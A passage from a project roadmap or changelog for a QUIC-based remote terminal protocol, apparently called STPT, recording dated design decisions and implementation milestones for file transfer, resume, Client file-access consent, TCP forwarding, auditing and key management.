- ✅ 2026-11-08 User decision: one bidirectional stream per Channel, sequential operations within it, several Channels for parallelism. The user requested a single default stream and optional bounded parallelism. Design defaults: Client offers 1 Channel; Server caps the negotiated maximum with its configurable limit (recommended default 8). Additional Channels open as needed, within the shared QUIC stream budget.
- ✅ 2026-11-08 Protocol design: optional negotiated capability 1 with parameter map (profile version 1, maximum simultaneous Channels); Channel kind 2; acceptance message FILES_READY (0x4000). Negotiation keeps existing terminal-only peers compatible without changing the draft wire version. The Server may narrow the offered maximum; it cannot increase it.
- ✅ 2026-11-08 Protocol design: Client opens the Channel, Server authorizes it for the authenticated Account; no Client filesystem access is granted. Stream interruption is not a success acknowledgement and implies no automatic rollback or safe retry. Operation, partial-file and resume details are deferred to PE002–PE005.
- PE001 specifies the Channel envelope in PROTOCOL.md §16. The file-transfer profile remains incomplete until subsequent PE items define file operations. No implementation is claimed; the program roadmap RE001 stays open.

# 14	File operations (PE002)
- ✅ 2026-11-17 User accepted the operation set: read, write, directory listing, directory creation, removal and rename. Protocol design adds stat for inspection of one entry; the metadata representation remains PE005.
- ✅ 2026-11-17 Protocol design: FILE_REQUEST, FILE_RESULT, FILE_ENTRIES and FILE_ACCEPTED are capability-1 messages on the file Channel. One outstanding operation, monotonically increasing Channel-local IDs, exactly one final result; transfer acceptance is not success. Listing streams bounded batches, without a snapshot guarantee. PE003 must define transfer data and synchronization before a Channel can be reused after a transfer failure.
- ✅ 2026-11-17 Protocol design: normal Account filesystem authority, including ACLs and quotas; no privileged permission bypass, no shell execution, no implicit home-directory jail. File-service policy is independent of terminal access. All actual accesses, staging and cleanup included, must preserve these boundaries despite path races.
- ✅ 2026-11-17 Protocol design: create-only write and no-replace rename by default; replacement requires an explicit request. Uploads use private staging and atomic publication after verification, preserving the old destination until publication. No promise of power-loss durability. Interrupted publication has an unknown outcome if its result is lost; no blind retry or cross-Connection exactly-once guarantee.
- ✅ 2026-11-17 Protocol design: no recursive primitives or automatic parent creation. Remove acts on one entry (only empty directories); rename is atomic or unsupported, with no copy/delete fallback. Read is limited to regular files. Final symbolic links are not followed for stat/remove/rename or upload replacement; platform-specific path and reparse-point details remain PE005.
- ✅ 2026-11-17 Protocol design: file results have a separate portable status namespace; native errors and diagnostic text stay out of wire results. Failed/incomplete listing and download are not success. Unpublished staging is cleaned up unless future PE004 retention explicitly applies; cleanup failures are logged and remaining data stays protected.
- PE002 is specified in PROTOCOL.md §16.5–§16.9. The profile remains incomplete and cannot be selected for interoperable service until PE003–PE005 define transfer framing, resume, paths and metadata. RE001–RE004 remain unimplemented.

# 15	File data transfer (PE003)
- ✅ 2026-11-17 Protocol design: FILE_DATA (0x4005), FILE_END (0x4006) and FILE_RECEIVED (0x4007) extend capability 1. One sequential transfer from offset 0, explicit operation IDs and contiguous byte offsets; default chunks 32 KiB, maximum 60 KiB, always within the full-message limit. QUIC handles ordering and retransmission; no per-chunk acknowledgement, compression or sparse-hole encoding.
- ✅ 2026-11-17 Protocol design: write declares its exact length in FILE_REQUEST; FILE_ACCEPTED echoes it or supplies the opened source length for read. Checked counts support files above 4 GiB up to 2^61 - 1 bytes, the whole-byte input bound for SHA-256. Smaller native and policy limits remain enforceable without file-sized allocation.
- ✅ 2026-11-17 Protocol design: incremental hashing over the actual file bytes and a final byte count. The receiver checks both before success or publication. Empty files have an explicit end and empty-sequence digest. This verifies the transferred bytes and complements TLS.
- ✅ 2026-11-17 User decision (draft-38): BLAKE3 is required and used by default. SHA-256 is optional. The Client requests the optional algorithm explicitly and the Server confirms the exact ID or returns UNSUPPORTED. PE004 must retain the same algorithm ID on resume.
- ✅ 2026-11-17 Implementation reference for RE002: reuse RHCU's incremental hashing pattern and its practice of storing the selected algorithm with verification state. In STPT the digest is carried as 32 raw bytes. RHCU's local commands and manifest format are outside the file transfer profile.
- ✅ 2026-11-17 Protocol design: upload ends with Client FILE_END, Server verification/publication and FILE_RESULT. Download ends with Server FILE_END, Client FILE_RECEIVED after verification/local writes, and Server FILE_RESULT. A consumed end/receipt boundary permits reuse even after an integrity failure; early receiver failure aborts only the file Channel rather than draining arbitrarily large data or sending a premature result. Both directions must be serviced during bulk transfer.
- ✅ 2026-11-17 Protocol design: transfer only the initial declared length; premature source EOF is failure, appended bytes are excluded, concurrent in-place changes need not be detected. Source failure can send a nonzero FILE_END at a frame boundary; partial frames cannot be replaced with end messages. No successful operation without the final result; lost upload results retain PE002's unknown-outcome rule.
- ✅ 2026-11-17 Protocol design: bounded queues and QUIC backpressure, live resource enforcement and a recommended configurable 60 s no-progress deadline, separate from total duration and keep-alives. Resume and validation/retention of partial files remain PE004; paths and metadata remain PE005.
- PE003 is specified in PROTOCOL.md §16.10–§16.13. No program implementation or runtime validation is claimed; RE001–RE004 remain open. Profile 1 remains incomplete until PE004–PE005.

# 16	Interrupted file transfers (PE004)
- ✅ 2026-11-17 Resume is an explicit operation on a new authenticated file Channel. Upload and download resume are independently optional. Each attempt keeps the original Account, Server Identity, path, length and hash algorithm. Uploads also keep the replacement policy.
- ✅ 2026-11-17 Both sides reread the saved prefix using bounded buffers. The verified offset starts the suffix exchange and the existing FILE_END digest covers the complete file. BLAKE3 and optional SHA-256 use the same rules. A download requires only local Client state and checks the reopened source length and prefix. The suffix comes from the current source.
- ✅ 2026-11-17 Uploads opt in before sending data. An unpredictable token identifies private staging for one Account and one active writer. The Server checkpoints complete contiguous blocks after eligible interruption, enforces retention limits and rechecks access on resume and publication. The recommended idle retention is one hour. Tokens expire on Server restart.
- ✅ 2026-11-17 A complete upload FILE_END consumes the token before publication may begin. An ambiguous final result stays unknown. The Client may retry a busy resume with bounded backoff and may automatically resume a write only when it can rule out sending a complete FILE_END. A refused resume requires a separate decision before starting over.
- PE004 is specified in PROTOCOL.md §16.14–§16.17. RE003 remains open.

# 17	File paths and metadata (PE005)
- ✅ 2026-11-17 Protocol design. Paths are absolute and carry an explicit platform kind. POSIX components preserve native bytes, including non-UTF-8 names. Windows components use Unicode and a local drive letter. UNC, device namespaces and alternate streams are outside profile 1. Windows operations do not traverse reparse points. Local copies validate names and handle collisions before using remote names as local path components.
- ✅ 2026-11-17 Protocol design. Stat and bounded listings return the entry kind, logical size for regular files and optional modification time and platform attributes. Links are reported as entries. The profile does not transfer owners, ACLs or source metadata. An unsupported name or an oversized entry causes a failed listing result.
- ✅ 2026-11-17 Protocol design. Uploads publish a private new object under the Account's authority. Replacement uses that object's metadata and access controls. Directory creation and rename use native semantics under Server policy. Resume repeats the exact original wire path and checks that the upload destination parent still resolves to the same directory.
- PE005 is specified in PROTOCOL.md §16.18–§16.20. File transfer profile 1 is specified in draft form. RE001–RE004 remain open.

# 18	Tier PE scenario review
- ✅ 2026-11-21 Specification walkthrough of PE001–PE005: empty and large files, listing failures, authorization, storage exhaustion, integrity failures, interrupted publication, resume state and cross-platform paths. Results and section references are recorded in docs_en/PE_REVIEW.md; no program or runtime validation is claimed.
- ✅ 2026-11-21 Draft-41 clarifies rename's required destination, omission of native dot entries, integrity-error precedence, operation-wide progress timeouts and explicit storage of the original upload parent identity. Timeout and resource-limit registries now include file operations. Wire allocations and the draft wire version are unchanged.

# 19	File Channel envelope implementation (RE001)
- ✅ 2026-11-21 The program implements capability-1 negotiation, FILES_READY and kind-2 dispatch after authentication, independently of terminal Sessions. Server `max_file_channels` defaults to 8; 0 disables selection. Terminal commands retain their existing offers; the internal Client API can offer file Channels explicitly. The wire version is unchanged.
- ✅ 2026-11-21 Per-Connection admission slots cover opening and both stream directions. Limits, cancellation and opening timeouts affect only the file Channel; protocol violations close the Connection. File stream priority is below control and terminals. No filesystem access or file operations are implemented: FILE_REQUEST currently aborts its Channel with INTERNAL_ERROR until RE002 supplies the dispatcher. No full file-profile conformance is claimed.
- At the RE001 milestone, RE002–RE004 remained open. Current implementation status is recorded in §20–§23; envelope architecture is in the program's docs_en/ARCHITECTURE.md §12.

# 20	File operations implementation (RE002)
- ✅ 2026-11-21 `stpt fs` implements explicit push/pull/stat/list/mkdir/remove/rename, with existing trust/authentication and no terminal Session. Server paths are absolute POSIX paths; mandatory kind/size metadata is supported. At this milestone resume requests received UNSUPPORTED, without implicit restart; RE003 and RE004 remained open. Subsequent resume implementation is recorded in §21.
- ✅ 2026-11-21 Filesystem work runs in a private worker of the same binary under Account groups/GID/UID, without a shell or credential changes on the async runtime's threads. A bounded private pipe protocol separates it from QUIC; operations, staging and cleanup all retain Account authority. Parent directories and enumerated directories are pinned with descriptors. The Server never obtains Client file access from a file Channel.
- ✅ 2026-11-21 BLAKE3 uses the maintained reference crate as required by PE003; optional SHA-256 reuses AWS-LC. Both ends verify bounded sequential transfers, exact lengths and final receipt/result boundaries. The Client and Server default to an 8 GiB file limit and a configurable 60 s no-progress deadline; the Server caps active workers at 32. Limits, cancellation, cleanup and protocol violations preserve Channel/Connection scopes.
- ✅ 2026-11-21 Conservative implementation limit: uploads use Linux atomic no-replace publication and cannot overwrite an existing destination, including when replacement is requested. This returns UNSUPPORTED rather than weakening §16.6's regular-file-only replacement condition with a check/rename race. Explicit rename replacement uses native compatible-entry semantics; local pull replacement follows explicit Client policy. No protocol requirement was weakened.
- ✅ 2026-11-21 Tests passed on Windows and Linux, including root Server/nobody Account permission separation, fault injection and real Windows Client/Linux Server transfer. Architecture, CLI details and validation are in the program README and docs_en/ARCHITECTURE.md §13. Version 0.3.4-0; draft wire version remains 0xFF000001. Push is deferred until Tier RE is finished at the user's request.

# 21	File resume implementation (RE003)
- ✅ 2026-11-22 Program 0.3.5-0 implements explicit `fs push/pull --resume-state DIRECTORY`. A new authenticated file Channel resumes with the same verified Server Identity, Account, exact path, algorithm, length and replacement policy. Both sides reread bounded prefixes and verify the whole logical file. A refused resume never restarts from zero or changes algorithm. Lost modifying results remain potentially unknown; no automatic retry or exactly-once guarantee is claimed.
- ✅ 2026-11-22 Upload tokens are unpredictable, private lookup keys bound to a running Server instance and Account authority. An exclusive lease owns an Account-credential worker with pinned staging and parent descriptors. Only detected loss/TIMEOUT before complete END permits retention. Current credential/policy/parent checks precede reuse; complete END consumes the record before publication. Cancellation, errors and shutdown clean staging. Retention reserves declared lengths: 4 uploads/8 GiB per Account, 16 uploads/16 GiB total, 1 h idle; retained workers count toward the global 32-worker limit. Retention is admitted on a fresh Channel's first request.
- ✅ 2026-11-22 Download resume is stateless at the Server; Client private, locked checkpoints retain only complete written DATA messages, truncate unconfirmed tail bytes and verify source length/prefix before suffix transfer. Unix owner/mode and Windows protected DACLs guard Client state. Success/cancellation remove record/partial files while preserving the lock inode. Zero-offset downloads require an explicit fresh attempt. Client state must permit native publication to the intended destination filesystem.
- ✅ 2026-11-22 Tests cover interrupted and resumed exchanges, both algorithms, full hashes, changed prefixes/parent identity, exclusive/busy/consumed tokens, Account isolation, quotas, expiry and cancellation. Validation details and implementation limits are in the program docs_en/ARCHITECTURE.md §14. At this milestone RE004 remained open; its subsequent available-platform implementation is recorded in §22. Existing upload replacement restrictions remain. Push remains deferred until Tier RE is finished.

# 22	Path and metadata implementation (RE004)
- ✅ 2026-11-22 Program 0.3.6-0 implements native-byte POSIX CLI paths, Windows drive-path encoding and shared component validation, including reserved DOS device/namespace/ADS restrictions and scalar Unicode without lossy conversion or case/name normalization. Resume retains exact wire path binding. Linux returns UNSUPPORTED for Windows path kind; malformed shapes remain protocol violations and invalid supported-path contents remain operation refusals.
- ✅ 2026-11-22 Linux stat/list report non-followed final-entry kind, regular size, modification time (including pre-epoch fractions) and low-nine-bit POSIX rwx mode. Client parsing validates corresponding path-kind attributes, Windows Unicode names/read-only metadata and unknown fields/kinds conservatively. Optional `--metadata` preserves the default CLI columns. No source metadata is copied or accepted as a setter; upload privacy/native rename policy remains in force.
- ✅ 2026-11-22 At the RE004 milestone Windows Server execution still awaited RC008; its subsequent implementation is recorded in §23, and native Windows file service in §24. Windows Client grammar/metadata handling is complete for RE004; native Windows Account/drive/reparse traversal and publication were deferred at that milestone and are now implemented in §24. Codec validation is not claimed as native filesystem authorization or race-free reparse enforcement. No Windows Server conformance claim is made.
- ✅ 2026-11-22 Tests cover path/Unicode/device boundaries, metadata ranges/platform applicability, actual Unix non-UTF-8 CLI, symlink metadata and private upload policy; program docs_en/ARCHITECTURE.md §15 records final validation. Tier RE scenario review remains pending and push is explicitly deferred until the user has reviewed the whole Tier.

# 23	Windows terminal Server (RC008)
- ✅ 2026-11-22 Program 0.4.0-0 enables Windows 11 Server mode with ConPTY and the shared Session/Attachment/request runtime. G2 is resolved. Windows serves only the exact current process Account and token, including its elevation; no password logon, S4U or cross-Account switching is claimed. Other Accounts are refused uniformly. RK007 added service installation in STPT 0.7.32-0 (2026-12-13).
- ✅ 2026-11-22 Windows PowerShell is the fixed Account shell with NoProfile and a rebuilt environment. Login initializes UTF-8/TERM. Argv traverses a private helper of the same binary with bounded CBOR/base64 arguments, avoiding shell interpretation of argument data; implicit batch files are refused. There is no new wire message or cryptographic primitive.
- ✅ 2026-11-22 Processes start suspended and enter an owned kill-on-close Job before running. ConPTY and pipe I/O have bounded buffers; a dedicated reader drains during pseudoconsole close. Resize, INT through ConPTY, native Job termination and 32-bit exit status map existing protocol semantics. Sessions survive Connection closure, and even a forced Server exit kills descendants. Configuration/key ACLs are checked using opened handles; private keys are atomically protected. Installation and configuration ancestor paths must remain trusted.
- ✅ 2026-11-22 Windows native file operations are not supplied by ConPTY. At the RC008 milestone G3 disabled file capability selection; the subsequent native file backend resolves it (§24). RE004's Client grammar/metadata remains available; no Windows Server file-profile conformance is claimed. Tier RE scenario review and push remain pending the user's review.
- ✅ 2026-11-22 Tests exercise real Windows Server authentication, exact argv/Unicode, shell/stdout/stderr/status, interactive login, ConPTY input/resize/reconnect/interrupt, Session controls, owned descendant and shutdown cleanup, ACL refusal and Linux regressions. Program docs_en/ARCHITECTURE.md §16 records final validation.

# 24	Windows file service (G3)
- ✅ 2026-11-22 Program 0.4.1-0 enables capability 1 on Windows with the existing configured limits and exact current Account/token restriction. G3 is resolved. RE001–RE004 now include native file operations on both primary platforms; complete Tier RE scenario review and push remain pending the user's review. Wire version/profile and normative message rules are unchanged.
- ✅ 2026-11-22 Paths resolve actual local drive roots to volume GUIDs, excluding network/substituted aliases. Each component is opened relative to its pinned parent without reparse traversal; final links may be inspected or mutated as entries. Listing uses the actual directory handle, bounded native batches and strict scalar Unicode. Metadata includes size, canonical signed mtime and read-only status; no source ACLs, times or attributes are copied.
- ✅ 2026-11-22 The same binary's private worker inherits the current token and uses the shared bounded transfer/retention state machine. Uploads use protected non-inherited owner/SYSTEM/Administrators ACLs and delete-on-close handles. After verification, native no-replace hard-link publication relative to the pinned parent preserves privacy and checks current destination authority. Parent identity, exact resume binding, exclusive leases, quotas and one-time tokens remain enforced. Existing-target upload replacement still returns UNSUPPORTED, including with --replace. Unsupported native facilities have no weaker fallback.
- ✅ 2026-11-22 Tests cover real Windows CLI/QUIC transfer/resume/management, Unicode and unrepresentable names, junction refusals, readonly/pre-epoch metadata, concurrent terminal use, deadlines/limits, token lifecycle, digest failure, racing destinations, forced worker/Server cleanup and destination ACL changes. Final checks: Windows 264 passed; Ubuntu VM 297 passed with 6 existing ignored tests; root Linux file suite 57 passed; Clippy all targets passed on both. Program docs_en/ARCHITECTURE.md §17 records validation scope and native SDK details. No dependency crate was added.

# 25	Tier RE scenario review
- ✅ 2026-11-22 Program 0.4.1-1 completes the implementation scenario review of RE001–RE004 on Windows and Linux. docs_en/RE_REVIEW.md and the program report map all 30 PE review scenarios to native or shared evidence and explicit limits. This supersedes the earlier pending-review milestone notes in §19–§24.
- ✅ 2026-11-22 Fixed Channel-local active FIN handling and continued deadline/cancellation monitoring after input completion. Fixed Client staging-source substitution through pinned native publication; strengthened actual checkpoint-file owner/privacy checks before writing. No normative wire rule, new dependency, later Tier feature or weaker fallback is introduced.
- ✅ 2026-11-22 Windows standard suite 273 passed; Linux 308 passed with six historical unrelated skips; a real 4-GiB-plus-64-KiB download passed separately on each platform. A root Linux file run passed 61 and Clippy passed on both. The large case is explicitly run despite its default manual-test exclusion. Filesystems were not filled; write failures used safe native mapping/injection. Existing-target push replacement remains UNSUPPORTED and Windows still uses its exact current Account/token.
- ✅ 2026-11-22 The user authorized commit and push after this review whether fixes were needed or not. Lost modifying outcomes remain unknown and no universal filesystem/security certification is claimed.

# 26	Atomic Windows Client checkpoint creation
- ✅ 2026-11-22 Program 0.4.1-2 creates Windows state directories/files with an explicit current-user owner and protected owner/SYSTEM DACL at native creation. Existing unsafe objects or reparses are refused before reading, truncating or writing. This closes the interval in which a briefly inherited ACL could let another reader retain access despite a later restriction.
- ✅ 2026-11-22 The final Windows standard suite passed 273 tests and Clippy passed, with extended native owner/DACL assertions. Linux runtime behavior is unchanged from the validated 0.4.1-1 run; that run passed 308 plus the explicit large transfer and root file suite 61. The review reports distinguish execution versions rather than claiming a new Linux run for a Windows-only change. No normative wire change or dependency is introduced.

# 27	Client file access trust model (PF001)
- ✅ 2026-11-24 The local Client owns each grant. Bind it to one live Attachment and its authenticated Connection, Account, Server Identity and Session. A Session can outlive its Client or be shared by several devices. Session ownership therefore cannot identify whose files the user agreed to expose. Same-Connection migration preserves consent. Reattach requires fresh consent.
- ✅ 2026-11-24 Local approval identifies the object, rights and duration. Separate it from the remote terminal because the Server controls terminal output. A request cannot prove a remote program's identity. A directory mount requires the explicit warning and local yes recorded in §6.
- ✅ 2026-11-24 Default to denial. Distinguish one operation from continuing access, consume one-shot approval on admission, and check object confinement and authority during every operation. Stop work on revocation or loss of the binding. Previously disclosed bytes and committed changes remain with the recipient.
- PF001 is specified in PROTOCOL.md §17. PF002–PF004 define subsequent request, Channel and mount mechanics. RF001 remains open.

# 28	Routing requests from a Session (PF002)
- ✅ 2026-11-24 Bind the local caller to a Running Session through a protected Session-specific interface. The public STPT_SESSION value identifies the Session for display and cannot establish the caller's authority.
- ✅ 2026-11-24 Select implicitly only when exactly one Attachment is live. With several, expose their IDs to the Session caller and require an explicit selection. Shared terminals merge input and background jobs may have no initiating keyboard. Guessing from activity, or filtering out older Clients before counting, could prompt the wrong person.
- ✅ 2026-11-24 Pin the selected Attachment and Connection for the attempt. If A and B share a Session and the caller selects A, detaching A cancels the attempt even if B remains or A reconnects. Joining B after selection also cannot redirect the request. Network migration on the same Connection preserves the route.
- ✅ 2026-11-24 Carry each proposal on its own PF003 Server-opened Channel. The stream associates replies and cancellation with one local caller, including concurrent calls. Terminal replay and the Client-initiated control request registry retain their existing semantics.
- PROTOCOL.md §17.4 specifies routing. PF003 covers the wire exchange and trusted confirmation, PF004 the mount lifecycle.

# 29	Server-opened Client file access Channel (PF003)
- ✅ 2026-11-24 Negotiate capability 2 independently of ordinary file transfer. One Server-initiated kind-3 stream carries one proposal to one Attachment. Limit admitted Channels separately from QUIC stream credit. Existing peers can omit the capability and retain their current wire version.
- ✅ 2026-11-24 Profile 1 supports reading one Client-selected regular file and creating one new Client-selected file. The request states direction and, for creation, exact size. No remote path hint is needed. This keeps the local selection private and makes the consent prompt precise. Directory mounts and their continuing rights belong to PF004.
- ✅ 2026-11-24 PENDING separates stream admission from user interaction. APPROVED records a local decision. START lets the Server check that the originating call still exists before any bytes or metadata are disclosed. If cancellation crosses START, the Client's observed order and publication boundary govern the effect. A lost modifying result may leave the caller with an unknown outcome.
- ✅ 2026-11-24 Reuse §16 size bounds, BLAKE3 verification and status semantics with dedicated capability-2 frames. An affirmative answer, a stream FIN and successful publication are distinct events. Only the operation result or verified local delivery establishes success for the caller.
- ✅ 2026-11-24 Apply finite opening, consent, start and progress deadlines. Ordinary refusals disclose no local path information. Cancellation, timeouts and resource refusals affect one proposal. The complete wire exchange is specified in PROTOCOL.md §17.5–§17.7.

# 30	Client directory mounts (PF004)
- ✅ 2026-11-24 The first mount profile is read-only. Capability 3 extends capability 2 so a Client can support individual transfers without offering directory access. One Server-opened Channel holds one continuing grant. The Server chooses its own Session-private mountpoint; the Client chooses and pins the local directory.
- ✅ 2026-11-24 Approval covers repeated listing, metadata and regular-file reads throughout the selected subtree. Require an explicit local yes after warning that Server root can read and copy files. Consent is specific to the selected Attachment even when multiple Clients share a Session. A read-only mount still transfers information that unmount cannot recall.
- ✅ 2026-11-24 Use relative native components, bounded complete directory listings and positional reads through mount-local open handles. Oversized listings fail explicitly in profile 1. No mutation, execution or link traversal. Linux FUSE implementation belongs to RF004; a Server without a suitable isolated backend omits the capability.
- ✅ 2026-11-24 A successful mount survives exit of its setup command. Detach of the granting Attachment, Session end, loss of the Connection or local revocation ends it without peer acknowledgement. A busy mountpoint may outlive revocation only as a disconnected view. Neither a second Attachment nor a reconnect inherits the grant.

# 31	Tier PF scenario review
- ✅ 2026-11-24 Reviewed PF001–PF004 together. Draft-54 makes target selection and pinning one registry decision, binds consent to the selected object across START, and orders cancellation against START, publication and result delivery.
- ✅ 2026-11-24 The mount extension defines action 3 only when selected. Mount handoff ends setup-caller ownership. Revocation wins over undelivered I/O completions for an invalidated instance, including when its mountpoint is later reused. The prompt explains the exposure to other users driving the same Session.
- The [scenario report](../docs_en/PF_REVIEW.md) records the event orders and outcomes to verify during RF implementation.

# 32	Client grant lifecycle implementation (RF001)
- ✅ 2026-11-24 Program 0.4.2-0 scopes local tickets and pinned selections to a single authenticated terminal Attachment. Each fresh opening creates an independent owner. Reattach cannot inherit consent. Local approval, one-time admission and checks at use are separate transitions. Cancellation removes the proposal or grant in any phase.
- Unit scenarios cover local permission state and pinned object identity. Trusted prompt/input isolation, cancellation on the wire and actual mount teardown remain implementation work in RF003–RF004.

# 33	Session-local command implementation (RF002)
- ✅ 2026-11-24 Program 0.4.3-0 adds `stpt session attachments|read|create|mount`. Linux binds callers through the inherited Session socket and kernel UID/session checks. Windows binds callers through kernel pipe-client identity and membership in the owned Session Job. The public Session ID alone grants no authority.
- ✅ 2026-11-24 The local Server pins one Attachment and its authenticated Connection under the registry lock and revalidates only that tuple. A selected Client that lacks capability 2 produces a local refusal. No reverse wire delivery or mount is implemented at this milestone.

# 34  Trusted local terminal and one-shot file access (RF003)

- ✅ 2026-11-24 The user chose a second local terminal for confirmation so a headless Client can participate. The user starts `stpt consent` and explicitly pairs the connecting Client. The prompt shows verified identity and Attachment context. The user chooses an absolute path and confirms the pinned selection with a fresh per-request answer.
- ✅ 2026-11-24 Version 0.4.4-0 implements capability 2 with one slot per Connection. The Server owns START and the Client owns admission and publication. A lost final create result after END can leave an unknown outcome. A new attempt requires fresh selection and consent.

# 35  Linux read-only mount implementation (RF004)

- ✅ 2026-11-24 The Linux implementation serves a read-only FUSE filesystem in a Session-private mount namespace. Existing one-shot create consent remains independent. Mounts permit regular-file reads, metadata and bounded directory enumeration.
- ✅ 2026-11-24 The second local terminal keeps the mount approval active until explicit revocation or binding loss. The Server owns the installed mount after handoff. Before handoff it requires a working FUSE worker and a pinned kernel abort handle so busy descriptors and working directories cannot prolong access.


# 36 TCP forwarding (PG001–PG004)

- ✅ 2026-11-25 Profile 1 binds rules and TCP flows to one authenticated Connection, independently of Sessions. Migration preserves them; reconnect creates new rules and never resumes TCP. A surviving Session cannot keep a Client-dependent socket alive. Session-persistent listeners would require a separate ownership/rebinding design and are outside this profile.
- ✅ 2026-11-25 Capability 4 selects modes and aggregate maxima. Kind 4 holds one rule, identified by its Connection-local QUIC stream ID; kind 5 carries one TCP flow. Separate framed DATA and QUIC FIN preserve backpressure and half-close. Rule cancellation aborts its sockets and pending DNS/connect work without affecting other rules or Sessions.
- ✅ 2026-11-25 Local mode pins a Server-side target; remote mode binds a Server listener to one locally configured Client target. The Server cannot name or replace that target. Dynamic mode is a restricted SOCKS5 CONNECT proxy with Server-side DNS, explicit exposure controls and no claim of full RFC 1928 conformance. UDP remains PG005, on request.
- ✅ 2026-11-25 Forwarding defaults to disabled under administrator policy. Each rule/flow intersects Account and Authentication Context permissions, with numeric candidate checks against DNS rebinding, explicit wildcard/ephemeral-port authorization and Account-level OS authority. Remote mode delegates its destination to the Client, so administrators may disable it entirely. Target services need their own authentication; STPT protects only the tunnel segment.
- ✅ 2026-11-25 Reviewed negotiation, cross-stream READY races, cancellation, half-close, DNS, listener exposure and resource exhaustion. [Acceptance scenarios](../docs_en/PG_REVIEW.md) describe required outcomes, not implementation test results. RG001–RG004 remain unimplemented; no program/platform gate has been resolved by this specification.


# 37 TCP forwarding implementation (RG001–RG004)

- ✅ 2026-11-25 Program 0.5.0-0 implements capability 4, kinds 4/5 and local/remote/dynamic TCP forwarding from §18. The foreground CLI runs one rule per command, prints the actual bind endpoint, has no automatic reconnect and creates no Session. UDP remains PG005/RG005 backlog.
- ✅ 2026-11-25 Server configuration explicitly enables modes per Account, numerical target/bind networks and ports, optional exact DNS names and remote ingress. Client configuration pins every remote target; non-loopback listener exposure requires local opt-in, and exposed SOCKS additionally requires a source allowlist. Policies are read once; restart applies changes and closes existing Connections.
- ✅ 2026-11-25 Unix DNS/bind/connect helpers execute the same image with Account groups/GID/UID and return authorized descriptors through private SCM_RIGHTS IPC. Missing executable permission fails closed. Windows retains the existing current canonical Account/process token boundary. No privileged fallback is provided.
- ✅ 2026-11-25 Review covers early remote dispatch, stale/wrong-direction IDs, cancellation, truncated frames, TCP half-close, independent STOP_SENDING, native DNS policy and Account/global resource ownership. Pending blocking work and helper reap retain both native and flow/rule reservations. Program docs_en/RG_REVIEW.md distinguishes runtime tests from specification walkthrough and documents coverage limits. Draft-60 records implementation without changing the wire format.


# 38 Tier RG full scenario review

- ✅ 2026-11-25 Program 0.5.0-1 fixes cancelled early-flow target contact, retained Account budget identity, explicit opening TIMEOUT, cancellation of blocked replies and omitted foreground route monitoring. PG001–PG004 semantics and wire allocations remain unchanged.
- ✅ 2026-11-25 All 41 scenarios were traced through native tests, authenticated Server cases, QUIC fault peers, controlled DNS/quotas and policy inspection. Both platforms exercise real default idle, partial opening, half-close and migration. Cross-platform transfers use end-to-end QUIC/TLS through a temporary SSH UDP relay because the direct UDP path did not answer. No network configuration was changed. [Evidence and limits](../docs_en/RG_REVIEW.md) distinguish controlled admission/resolution tests from native socket exhaustion or authoritative DNS attacks.

# 39 Server audit (PH001, PH004)

- ✅ 2026-11-27 PH001 defines Server-local events and common fields in PROTOCOL.md §19.1. Local ordering and scoped identifiers allow an auditor to follow a Session across Connections and attribute each action to the identity that performed it. Storage encoding is an implementation choice.
- ✅ 2026-11-27 PH004 limits records to structured metadata and excludes secret-bearing payloads at collection. Protected append, rotation, retention and visible loss reporting apply throughout the record lifecycle (§19.2–19.3). Administrators may require successful recording before admission. Cleanup and revocation must always remain possible.

# 40 Terminal recording and Session command history (PH002, PH003)

- ✅ 2026-11-27 PH002 makes input and output capture independent Server policy choices, both off by default. Recording at the Session preserves detached output and avoids duplicates on replay or fan-out. Only positively identified echo-on PTY input is eligible. Piped or uncertain input is omitted. Transcripts have protected storage and bounded retention (PROTOCOL.md §19.4).
- ✅ 2026-11-27 PH003 takes complete eligible lines from a Session-bound shell integration. This preserves shell editing and multiline commands without recording input to interactive applications. A report is a history entry, not evidence that a command ran. Collection is independently opt-in (§19.5).
- ✅ 2026-11-27 Capability 5 and the paged SESSION_HISTORY control request allow the owner Account to read retained history without attaching. Authorization is checked on every page. Removing the Session removes its history (§19.5–19.6).

# 41 Tier PH scenario review

- ✅ 2026-11-27 Admission under mandatory audit requires persistent acknowledgement before a side effect or content disclosure. Completion records describe the observed outcome. Scoped operation references distinguish overlapping requests, and automatic cleanup retains its Server cause. All storage opens, including rotated sinks and spools, require enforceable protection from Session processes.
- ✅ 2026-11-27 Capture follows accepted PTY writes and current policy. History producers require a Server-established Session binding. Prepared pages lose authorization on Session removal or read revocation until released to the stream. Clients validate whole pages before display. The [Tier PH review](../docs_en/PH_REVIEW.md) records the failure cases and implementation acceptance criteria.

# 42 Server audit implementation (RH001)

- ✅ 2026-11-27 Program 0.6.0-0 persists allowlisted event metadata through a bounded writer. The administrator can require durable admission. An operation whose outcome record is lost is never replayed. Linux uses root-controlled local storage and excludes root Session Accounts when configured. Windows separates the non-elevated Server from an elevated collector that verifies the producer PID and record digest. Program docs_en/RH_REVIEW.md records platform evidence and coverage limits. Capability 5 and content collection remain RH002/RH003 work.

# 43 Terminal recording implementation (RH002)

- ✅ 2026-11-28 Program 0.6.1-0 captures eligible output once at the Session source, including while detached. Account policy generations invalidate queued work on revocation. Linux uses root-controlled storage and Windows uses a separate elevated local recording collector. Both native PTY implementations suppress input capture under the delivery-time echo rule in §19.4. The six acceptance scenarios are tracked in the program RH_REVIEW.md.

# 44 Session command history implementation (RH003)

- ✅ 2026-11-28 Program 0.6.2-1 accepts reports from the original Session leader through a bound local endpoint. Shell callbacks require affirmative submission, history eligibility and echo evidence for the entire line. The Server retains encrypted entries in memory for the lifetime of the Session subject to retention limits. Collection and owner read permissions are independent. A read grant generation and Session ownership guard the first write of each page.

# 45 Authorized key files and labels (PI001)

- 2026-11-28: Preserve existing Ed25519 SPKI lines, including unlabeled keys and the first label for duplicate keys. Administrators install only the public line. Client generation uses the existing PEM PKCS#8 storage format. Per-key operation rights are specified in §12.6.

# 46 Per-key operation rights (PI002)

- 2026-12-19 (draft-114, RL003). Code 7 (CHANNEL_REJECTED) also covers control requests denied under §12.6. REQUEST_RESULT carries the request ID. The Connection stays open.

- 2026-11-28: Use an optional allowlist before the public key. Bind rights to each successful authentication and intersect them with existing gates. Reject ambiguous duplicates of restricted keys. Existing unrestricted files remain valid. Keys share OS Account authority.

# 47 Planned Server key rotation (PI003)

- 2026-11-28: Preserve explicit trust-store changes and strict TLS verification. The operator signs one successor per canonical address with the predecessor. Clients verify this public proof and possession of the successor before replacing the pin. A changed-key error alone grants no authority. Recovery after key loss or compromise uses an independent fingerprint.

# 48 FIDO2 user credentials (PI004)

